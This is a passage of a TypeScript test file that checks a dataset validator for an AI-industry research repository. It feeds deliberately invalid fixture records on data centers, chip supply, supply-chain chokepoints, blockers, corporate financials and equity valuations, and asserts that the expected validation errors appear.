        rep.errors.some(
          (e) => e.location.includes('src-p4r-bare-docket') && e.message.includes('does not exist on disk')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'open_corpora' &&
            e.location.includes('orphan-corpus-p4r') &&
            e.message.includes('0 composition rows in open_corpus_mixes')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4s enforces data_centers PUE >= 1.0, current <= planned MW, status bijection, date ordering, and tenant_org_ids FKs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4s-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${JSON.stringify({
          source_id: 'src-p4s-test',
          source_kind: 'dataset',
          title: 'Pass 4s Test Source',
          authors_or_org: 'Epoch AI',
          published_at: '2026-12-26',
          captured_at: '2026-12-26T00:00:00Z',
          canonical_url: 'https://epoch.ai/data/data_centers/data_centers.zip',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        })}\n`
      )
      appendFileSync(
        join(tmp, 'data', 'macro', 'data-centers.jsonl'),
        `${[
          JSON.stringify({
            facility_id: 'dc-p4s-pue-inv',
            name: 'PUE Inversion Test',
            owner_org_id: 'xai',
            country_iso2: 'US',
            region_state: 'TN',
            status: 'operational',
            current_it_power_mw: 1200,
            planned_it_power_mw: 1200,
            current_power_capacity_mw: 1000,
            power_capacity_mw: 1000,
            source_id: 'src-p4s-test'
          }),
          JSON.stringify({
            facility_id: 'dc-p4s-cur-gt-plan',
            name: 'Current > Planned Test',
            owner_org_id: 'xai',
            country_iso2: 'US',
            region_state: 'TN',
            status: 'operational',
            current_it_power_mw: 900,
            planned_it_power_mw: 900,
            current_power_capacity_mw: 1200,
            power_capacity_mw: 1000,
            source_id: 'src-p4s-test'
          }),
          JSON.stringify({
            facility_id: 'dc-p4s-op-zero',
            name: 'Operational Zero MW Test',
            owner_org_id: 'xai',
            country_iso2: 'US',
            region_state: 'TN',
            status: 'operational',
            current_power_capacity_mw: 0,
            power_capacity_mw: 500,
            source_id: 'src-p4s-test'
          }),
          JSON.stringify({
            facility_id: 'dc-p4s-bad-tenant',
            name: 'Dangling Tenant Test',
            owner_org_id: 'xai',
            tenant_org_ids: ['nonexistent-tenant-org'],
            country_iso2: 'US',
            region_state: 'TX',
            status: 'under_construction',
            current_power_capacity_mw: 0,
            power_capacity_mw: 500,
            source_id: 'src-p4s-test'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('dc-p4s-pue-inv') && e.message.includes('PUE < 1.0'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.location.includes('dc-p4s-cur-gt-plan') && e.message.includes('exceeds power_capacity_mw')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('dc-p4s-op-zero') && e.message.includes('requires current_power_capacity_mw > 0')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'data_centers' &&
            e.location.includes('dc-p4s-bad-tenant') &&
            e.message.includes('Dangling tenant_org_id')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4t enforces chip_supply uniqueness, 90% CI bounds, monotonicity, flow <= stock, and anti-zero-sentinel hygiene', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4t-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${JSON.stringify({
          source_id: 'src-p4t-test',
          source_kind: 'dataset',
          title: 'Pass 4t Test Source',
          authors_or_org: 'Epoch AI',
          published_at: '2026-12-26',
          captured_at: '2026-12-26T00:00:00Z',
          canonical_url: 'https://epoch.ai/data/ai_chip_sales.zip',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        })}\n`
      )
      appendFileSync(
        join(tmp, 'data', 'macro', 'chip-supply.jsonl'),
        `${[
          JSON.stringify({
            record_id: 'cs-p4t-dup-a',
            period_quarter: '2024-Q1',
            vendor_org_id: 'nvidia',
            chip_generation: 'TestChipA',
            shipped_units_est: 1000,
            shipped_units_p05: 900,
            shipped_units_p95: 1100,
            cumulative_units_est: 1000,
            quarterly_h100_eq_millions: 0.001,
            cumulative_h100_eq_millions: 0.001,
            source_id: 'src-p4t-test'
          }),
          JSON.stringify({
            record_id: 'cs-p4t-dup-b',
            period_quarter: '2024-Q1',
            vendor_org_id: 'nvidia',
            chip_generation: 'TestChipA',
            shipped_units_est: 1000,
            cumulative_units_est: 1000,
            source_id: 'src-p4t-test'
          }),
          JSON.stringify({
            record_id: 'cs-p4t-bad-ci',
            period_quarter: '2024-Q2',
            vendor_org_id: 'nvidia',
            chip_generation: 'TestChipB',
            shipped_units_est: 1000,
            shipped_units_p05: 1200,
            shipped_units_p95: 1500,
            cumulative_units_est: 500,
            quarterly_h100_eq_millions: 0.002,
            cumulative_h100_eq_millions: 0.001,
            implied_hardware_capex_usd_b: 0,
            source_id: 'src-p4t-test'
          }),
          JSON.stringify({
            record_id: 'cs-p4t-mono-1',
            period_quarter: '2024-Q1',
            vendor_org_id: 'amd',
            chip_generation: 'TestChipC',
            shipped_units_est: 1000,
            cumulative_units_est: 1000,
            cumulative_h100_eq_millions: 0.5,
            source_id: 'src-p4t-test'
          }),
          JSON.stringify({
            record_id: 'cs-p4t-mono-2',
            period_quarter: '2024-Q2',
            vendor_org_id: 'amd',
            chip_generation: 'TestChipC',
            shipped_units_est: 0,
            cumulative_units_est: 900,
            cumulative_h100_eq_millions: 0.4,
            source_id: 'src-p4t-test'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.table === 'chip_supply' && e.message.includes('Duplicate (period_quarter'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.location.includes('cs-p4t-bad-ci') && e.message.includes('shipped_units_p05 (1200) exceeds')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('cs-p4t-bad-ci') && e.message.includes('shipped_units_est (1000) exceeds cumulative')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('cs-p4t-bad-ci') && e.message.includes('zero-sentinel implied_hardware_capex')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('cs-p4t-mono-2') && e.message.includes('Non-monotonic cumulative_units_est')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4u enforces supply_chokepoints monotonic bounds, audited-node completeness, self-dependency, and primary_source_ids FK', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4u-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'geopolitics', 'supply-chokepoints.yaml'),
        `
- id: p4u-bad-lead
  name: "Inverted Lead Bounds"
  category: lithography
  country_iso2s: [NL]
  dominant_geography: "Veldhoven, NL"
  key_monopoly_companies: ["TestCo"]
  upstream_dependency_ids: [p4u-bad-lead]
  top_country_concentration_pct: 100
  lead_time_to_diversify_years: 10
  lead_time_years_low: 12
  lead_time_years_high: 15
  estimated_global_halt_months_if_failed: 48
  halt_months_low: 24
  halt_months_high: 36
  kinetic_or_embargo_risk_level: high
  natural_hazard_and_climate_risk: "Test hazard."
  engineering_defense_and_resilience: "Test defense."
  primary_source_ids: [src-nonexistent-p4u-fk]
  key_sites: []
  last_audited_at: "2026-12-26"
  notes: "Should trigger Pass 4u and Pass 3 errors."
- id: p4u-no-source
  name: "Audited Missing Source"
  category: optical_mirrors
  country_iso2s: [DE]
  dominant_geography: "Oberkochen, DE"
  key_monopoly_companies: ["TestOptics"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 100
  lead_time_to_diversify_years: 12
  kinetic_or_embargo_risk_level: critical
  natural_hazard_and_climate_risk: "Test hazard."
  engineering_defense_and_resilience: "Test defense."
  primary_source_ids: []
  key_sites: ["Oberkochen, DE"]
  last_audited_at: "2026-12-26"
  notes: "Should trigger missing primary_source_ids error."
- id: p4u-dup-corridor
  name: "Duplicate Corridor Unaudited"
  category: critical_mineral
  country_iso2s: [CL]
  dominant_geography: "Atacama, CL"
  key_monopoly_companies: ["TestMiner"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 45
  lead_time_to_diversify_years: 12
  kinetic_or_embargo_risk_level: medium
  natural_hazard_and_climate_risk: "Drought."
  engineering_defense_and_resilience: "Desalination."
  maritime_corridors: [trans_pacific, trans_pacific]
  notes: "Should trigger duplicate maritime_corridors error even while unaudited."
- id: p4u-air-no-ports
  name: "Audited Air Missing Ports"
  category: lithography
  country_iso2s: [NL]
  dominant_geography: "Veldhoven, NL"
  key_monopoly_companies: ["TestAir"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 100
  lead_time_to_diversify_years: 10
  lead_time_years_low: 8
  lead_time_years_high: 15
  estimated_global_halt_months_if_failed: 48
  halt_months_low: 24
  halt_months_high: 60
  annual_capacity_ceiling: "Test ceiling."
  sub_tier_dependencies: ["Test sub-tier"]
  primary_transport_mode: air_freight_dominant
  maritime_corridors: []
  key_ports_and_airports: []
  kinetic_or_embargo_risk_level: critical
  natural_hazard_and_climate_risk: "Test hazard."
  engineering_defense_and_resilience: "Test defense."
  primary_source_ids: [src-asml-20f-fy2025]
  key_sites: ["Veldhoven, NL"]
  last_audited_at: "2026-12-26"
  notes: "Should trigger missing key_ports_and_airports error."
- id: p4u-ocean-no-corridor
  name: "Audited Ocean Missing Corridors"
  category: critical_mineral
  country_iso2s: [CL]
  dominant_geography: "Atacama, CL"
  key_monopoly_companies: ["TestBulk"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 45
  lead_time_to_diversify_years: 12
  lead_time_years_low: 8
  lead_time_years_high: 18
  estimated_global_halt_months_if_failed: 18
  halt_months_low: 12
  halt_months_high: 30
  annual_capacity_ceiling: "Test ceiling."
  sub_tier_dependencies: ["Test sub-tier"]
  primary_transport_mode: ocean_heavy_bulk
  maritime_corridors: []
  key_ports_and_airports: ["Port of Antofagasta (CL)"]
  kinetic_or_embargo_risk_level: medium
  natural_hazard_and_climate_risk: "Test hazard."
  engineering_defense_and_resilience: "Test defense."
  primary_source_ids: [src-asml-20f-fy2025]
  key_sites: ["Escondida, CL"]
  last_audited_at: "2026-12-26"
  notes: "Should trigger missing maritime_corridors error."
- id: p4u-digital-ok
  name: "Audited Digital Exempt"
  category: eda_software
  country_iso2s: [US]
  dominant_geography: "California, US"
  key_monopoly_companies: ["TestEda"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 80
  lead_time_to_diversify_years: 7
  lead_time_years_low: 5
  lead_time_years_high: 12
  estimated_global_halt_months_if_failed: 24
  halt_months_low: 12
  halt_months_high: 36
  annual_capacity_ceiling: "Test ceiling."
  sub_tier_dependencies: ["PDKs"]
  primary_transport_mode: digital_ip
  maritime_corridors: []
  key_ports_and_airports: []
  kinetic_or_embargo_risk_level: high
  natural_hazard_risk_level: low
  primary_hazard_types: [seismic_tsunami]
  natural_hazard_and_climate_risk: "Export controls."
  engineering_defense_and_resilience: "Cloud replicas."
  primary_source_ids: [src-asml-20f-fy2025]
  key_sites: ["Sunnyvale, CA, US"]
  last_audited_at: "2026-12-26"
  notes: "Digital IP should pass with empty ports and corridors."
- id: p4u-local-utility-ok
  name: "Audited Local Utility Exempt"
  category: water
  country_iso2s: [US, TW]
  dominant_geography: "Taiwan & US Southwest"
  key_monopoly_companies: ["Regional Utilities"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 35
  lead_time_to_diversify_years: 3
  lead_time_years_low: 2
  lead_time_years_high: 6
  estimated_global_halt_months_if_failed: 6
  halt_months_low: 1
  halt_months_high: 12
  annual_capacity_ceiling: "Test utility ceiling."
  sub_tier_dependencies: ["Municipal reservoirs"]
  primary_transport_mode: local_utility
  maritime_corridors: []
  key_ports_and_airports: []
  kinetic_or_embargo_risk_level: medium
  natural_hazard_risk_level: high
  primary_hazard_types: [drought_water_stress, heatwave_wet_bulb]
  natural_hazard_and_climate_risk: "Drought and wet-bulb heat."
  engineering_defense_and_resilience: "Water recycling and dry cooling."
  primary_source_ids: [src-asml-20f-fy2025]
  key_sites: ["Phoenix, AZ, US"]
  last_audited_at: "2026-12-26"
  notes: "Local utility should pass with empty ports and corridors."
- id: p4u-dup-hazard
  name: "Duplicate Hazard Unaudited"
  category: rare_earth_magnets
  country_iso2s: [CN]
  dominant_geography: "Baotou, CN"
  key_monopoly_companies: ["TestMag"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 90
  lead_time_to_diversify_years: 7
  kinetic_or_embargo_risk_level: critical
  natural_hazard_risk_level: medium
  primary_hazard_types: [seismic_tsunami, seismic_tsunami]
  natural_hazard_and_climate_risk: "Test."
  engineering_defense_and_resilience: "Test."
  notes: "Should trigger duplicate primary_hazard_types error even while unaudited."
- id: p4u-dup-upstream
  name: "Duplicate Upstream Unaudited"
  category: packaging_substrate
  country_iso2s: [TW]
  dominant_geography: "Hsinchu, TW"
  key_monopoly_companies: ["TestDupUp"]
  upstream_dependency_ids: [asml-euv, asml-euv]
  top_country_concentration_pct: 80
  lead_time_to_diversify_years: 5
  kinetic_or_embargo_risk_level: high
  natural_hazard_and_climate_risk: "Test."
  engineering_defense_and_resilience: "Test."
  notes: "Should trigger duplicate upstream_dependency_ids error."
`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-dup-corridor') &&
            e.message.includes('duplicate maritime_corridors entry "trans_pacific"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-no-source') &&
            e.message.includes('requires non-null primary_transport_mode')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-air-no-ports') &&
            e.message.includes('requires at least 1 key_ports_and_airports entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-ocean-no-corridor') &&
            e.message.includes('requires at least 1 maritime_corridors entry')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('p4u-digital-ok'))).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('p4u-local-utility-ok'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-dup-hazard') &&
            e.message.includes('duplicate primary_hazard_types entry "seismic_tsunami"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-dup-upstream') &&
            e.message.includes('duplicate upstream_dependency_ids entry "asml-euv"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-no-source') &&
            e.message.includes('requires non-null natural_hazard_risk_level')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-no-source') &&
            e.message.includes('requires at least 1 primary_hazard_types entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-bad-lead') &&
            e.message.includes('lead_time_years_low (12) exceeds lead_time_to_diversify_years (10)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-bad-lead') &&
            e.message.includes('estimated_global_halt_months_if_failed (48) exceeds halt_months_high (36)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-bad-lead') &&
            e.message.includes('self-dependency')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-bad-lead') &&
            e.message.includes('requires at least 1 key_sites entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'foreign_key' &&
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-bad-lead') &&
            e.message.includes('src-nonexistent-p4u-fk')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-no-source') &&
            e.message.includes('requires at least 1 primary_source_ids entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-bad-lead') &&
            e.message.includes('requires non-null annual_capacity_ceiling')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'supply_chokepoints' &&
            e.location.includes('p4u-no-source') &&
            e.message.includes('requires at least 1 sub_tier_dependencies entry')
        )
      ).toBe(true)
      for (const boundField of [
        'lead_time_years_low',
        'lead_time_years_high',
        'halt_months_low',
        'halt_months_high'
      ] as const) {
        expect(
          rep.errors.some(
            (e) =>
              e.table === 'supply_chokepoints' &&
              e.location.includes('p4u-no-source') &&
              e.message.includes(`requires non-null ${boundField}`)
          )
        ).toBe(true)
      }
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4v enforces blockers deduped linked_chokepoint_ids/source_ids, citation requirement, and FKs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4v-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'registries', 'blockers.yaml'),
        `
- id: blk/p4v-dup-and-dangling
  order: 98
  name: "Duplicate and Dangling Blocker Links"
  ring: "3"
  mechanism: "Tests duplicate entries and dangling FKs on linked_chokepoint_ids and source_ids."
  affected_field_ids: []
  linked_chokepoint_ids: [tsmc-advanced-node, tsmc-advanced-node, nonexistent-spof-node]
  source_ids: [src-tsmc-20f-fy2025, src-tsmc-20f-fy2025, src-nonexistent-blocker-ref]
  tracking_indicators: ["test-metric"]
  current_severity_1_5: 4
  bull_falsification_trigger: "Valid bull falsification trigger."
  bear_confirmation_trigger: "Valid bear confirmation trigger."
- id: blk/p4v-unsourced-chokepoint
  order: 99
  name: "Unsourced Chokepoint Blocker"
  ring: "2"
  mechanism: "Tests that linking chokepoints requires at least one source_ids citation."
  affected_field_ids: []
  linked_chokepoint_ids: [copper-supply]
  source_ids: []
  tracking_indicators: ["test-metric"]
  current_severity_1_5: 4
  bull_falsification_trigger: "Valid bull falsification trigger."
  bear_confirmation_trigger: "Valid bear confirmation trigger."
`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'blockers' &&
            e.location.includes('blk/p4v-dup-and-dangling') &&
            e.message.includes('duplicate linked_chokepoint_ids entry "tsmc-advanced-node"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'blockers' &&
            e.location.includes('blk/p4v-dup-and-dangling') &&
            e.message.includes('duplicate source_ids entry "src-tsmc-20f-fy2025"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'foreign_key' &&
            e.table === 'blockers' &&
            e.location.includes('blk/p4v-dup-and-dangling') &&
            e.message.includes('nonexistent-spof-node')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'foreign_key' &&
            e.table === 'blockers' &&
            e.location.includes('blk/p4v-dup-and-dangling') &&
            e.message.includes('src-nonexistent-blocker-ref')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'blockers' &&
            e.location.includes('blk/p4v-unsourced-chokepoint') &&
            e.message.includes('require at least 1 primary source_ids citation')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4w enforces corporate_financials uniqueness, CIK, duration, FCF, FX, off-BS sum, ASC 280 & AI rev bounds', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4w-'))
    try {
      copyRepoToTmp(tmp)
      writeFileSync(
        join(tmp, 'data', 'macro', 'corporate-financials.jsonl'),
        `${[
          JSON.stringify({
            snapshot_id: 'cf-p4w-dup-1',
            org_id: 'nvidia',
            sec_cik: '0001045810',
            fiscal_period: 'FY2026',
            filing_type: '10-K',
            period_kind: 'annual',
            period_start_date: '2025-01-27',
            period_end_date: '2026-01-25',
            filing_date: '2026-02-25',
            reporting_currency: 'USD',
            fx_rate_to_usd: 1,
            total_revenue_usd_b: 215.9,
            ai_attributed_revenue_usd_b: 193.7,
            operating_cash_flow_usd_b: 100.0,
            capex_usd_b: 5.0,
            free_cash_flow_usd_b: 95.0,
            off_balance_sheet_leases_spv_usd_b: 12.0,
            uncommenced_lease_commitments_usd_b: 10.0,
            unconsolidated_vie_rvg_exposure_usd_b: 2.0,
            top_customers_count_disclosed: 4,
            top_customers_revenue_share_pct: 53.0,
            source_id: 'src-nvidia-10k-fy2026'
          }),
          JSON.stringify({
            snapshot_id: 'cf-p4w-dup-2',
            org_id: 'nvidia',
            sec_cik: '0000000001',
            fiscal_period: 'FY2026',
            filing_type: '10-K',
            period_kind: 'annual',
            period_start_date: '2025-01-27',
            period_end_date: '2026-01-25',
            filing_date: '2026-02-25',
            reporting_currency: 'USD',
            total_revenue_usd_b: 100.0,
            ai_attributed_revenue_usd_b: 120.0,
            source_id: 'src-nvidia-10k-fy2026'
          }),
          JSON.stringify({
            snapshot_id: 'cf-p4w-bad-ttm-and-math',
            org_id: 'amazon',
            sec_cik: '0001018724',
            fiscal_period: 'Q3-FY2026',
            filing_type: '10-Q',
            period_kind: 'quarterly',
            period_start_date: '2025-10-01',
            period_end_date: '2026-09-30',
            filing_date: '2026-10-30',
            reporting_currency: 'EUR',
            fx_rate_to_usd: null,
            operating_cash_flow_usd_b: 168.3,
            capex_usd_b: 215.2,
            free_cash_flow_usd_b: 10.0,
            off_balance_sheet_leases_spv_usd_b: 50.0,
            uncommenced_lease_commitments_usd_b: 30.0,
            unconsolidated_vie_rvg_exposure_usd_b: 5.0,
            top_customers_count_disclosed: 4,
            top_customers_revenue_share_pct: 25.0,
            source_id: 'src-nvidia-10k-fy2026'
          }),
          JSON.stringify({
            snapshot_id: 'cf-p4w-bad-2199',
            org_id: 'oracle',
            sec_cik: '0001341439',
            fiscal_period: 'FY2199',
            filing_type: '10-K',
            period_kind: 'annual',
            period_start_date: '2199-01-01',
            period_end_date: '2199-12-31',
            filing_date: '2199-12-31',
            reporting_currency: 'USD',
            source_id: 'src-nvidia-10k-fy2026'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('cf-p4w-dup-1'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-dup-2') &&
            e.message.includes('duplicate corporate_financials tuple')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-dup-2') &&
            e.message.includes('sec_cik "0000000001" does not match')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-dup-2') &&
            e.message.includes('ai_attributed_revenue_usd_b (120) exceeds total_revenue_usd_b (100)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-bad-ttm-and-math') &&
            e.message.includes('outside [75, 105]d')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-bad-ttm-and-math') &&
            e.message.includes('requires positive fx_rate_to_usd')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-bad-ttm-and-math') &&
            e.message.includes('FCF (10) != OCF (168.3) - CapEx (215.2)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-bad-ttm-and-math') &&
            e.message.includes('off_balance_sheet_leases_spv_usd_b (50)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-bad-ttm-and-math') &&
            e.message.includes('ASC 280 violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'corporate_financials' &&
            e.location.includes('cf-p4w-bad-2199') &&
            e.message.includes('2030-12-31 sentinel guard')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4x enforces equity_valuations uniqueness, scope/period, Shiller bounds, bps scale, top-10, ADR/mcap & guidance', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4x-'))
    try {
      copyRepoToTmp(tmp)
      writeFileSync(
        join(tmp, 'data', 'macro', 'equity-valuations.jsonl'),
        `${[
          JSON.stringify({
            snapshot_id: 'eq-p4x-ok-idx',
            entity_scope: 'market_index',
            org_id: null,
            ticker_or_index: 'SP500',
            period: '2026-12',
            shiller_cape: 38.33,
            shiller_tr_cape: 40.78,
            shiller_excess_cape_yield_pct: 0.96,
            hy_credit_spread_bps: 355,
            ig_credit_spread_bps: 96,
            baa_10y_spread_bps: 158,
            index_top10_concentration_pct: 38.28,
            index_top10_securities_pct: 36.61,
            source_id: 'src-nvidia-10k-fy2026'
          }),
          JSON.stringify({
            snapshot_id: 'eq-p4x-bad-dup-idx',
            entity_scope: 'market_index',
            org_id: null,
            ticker_or_index: 'SP500',
            period: '2026-12',
            shiller_cape: 38.33,
            shiller_tr_cape: 30.0,
            hy_credit_spread_bps: 3.55,
            ig_credit_spread_bps: 96,
            baa_10y_spread_bps: 1.58,
            index_top10_concentration_pct: 36.0,
            index_top10_securities_pct: 39.0,
            source_id: 'src-nvidia-10k-fy2026'
          }),
          JSON.stringify({
            snapshot_id: 'eq-p4x-bad-sp500-null',
            entity_scope: 'market_index',
            org_id: 'nvidia',
            ticker_or_index: 'SP500',
            period: '2026-Q4',
            shiller_cape: null,
            source_id: 'src-nvidia-10k-fy2026'
          }),
          JSON.stringify({
            snapshot_id: 'eq-p4x-bad-pub',
            entity_scope: 'public_company',
            org_id: null,
            ticker_or_index: 'TSM',
            period: '2026-10',
            market_cap_or_valuation_usd_b: 12000,
            post_earnings_reaction_pct: 75,
            capex_guidance_direction: 'raised',
            earnings_release_date: null,
            capex_guidance_notes: null,
            source_id: 'src-tsmc-20f-fy2025'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('eq-p4x-ok-idx'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-dup-idx') &&
            e.message.includes('duplicate equity_valuations tuple')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-dup-idx') &&
            e.message.includes('shiller_tr_cape')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-dup-idx') &&
            e.message.includes('hy_credit_spread_bps (3.55)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-dup-idx') &&
            e.message.includes('ig_credit_spread_bps (96) exceeds hy_credit_spread_bps')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-dup-idx') &&
            e.message.includes('baa_10y_spread_bps (1.58)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-dup-idx') &&
            e.message.includes('index_top10_concentration_pct (36)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-sp500-null') &&
            e.message.includes('requires org_id=null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-pub') &&
            e.message.includes('requires non-null org_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-pub') &&
            e.message.includes('market_cap_or_valuation_usd_b (12000)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-pub') &&
            e.message.includes('requires non-null capex_guidance_notes')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'equity_valuations' &&
            e.location.includes('eq-p4x-bad-pub') &&
            e.message.includes('requires non-null earnings_release_date')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4y enforces structured_financing_deals dedup, temporal order, historical/depreciation exclusion, SPV/circular guards & E1 SEC accession', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4y-'))
    try {
      copyRepoToTmp(tmp)
      writeFileSync(
        join(tmp, 'data', 'macro', 'structured-financing-deals.jsonl'),
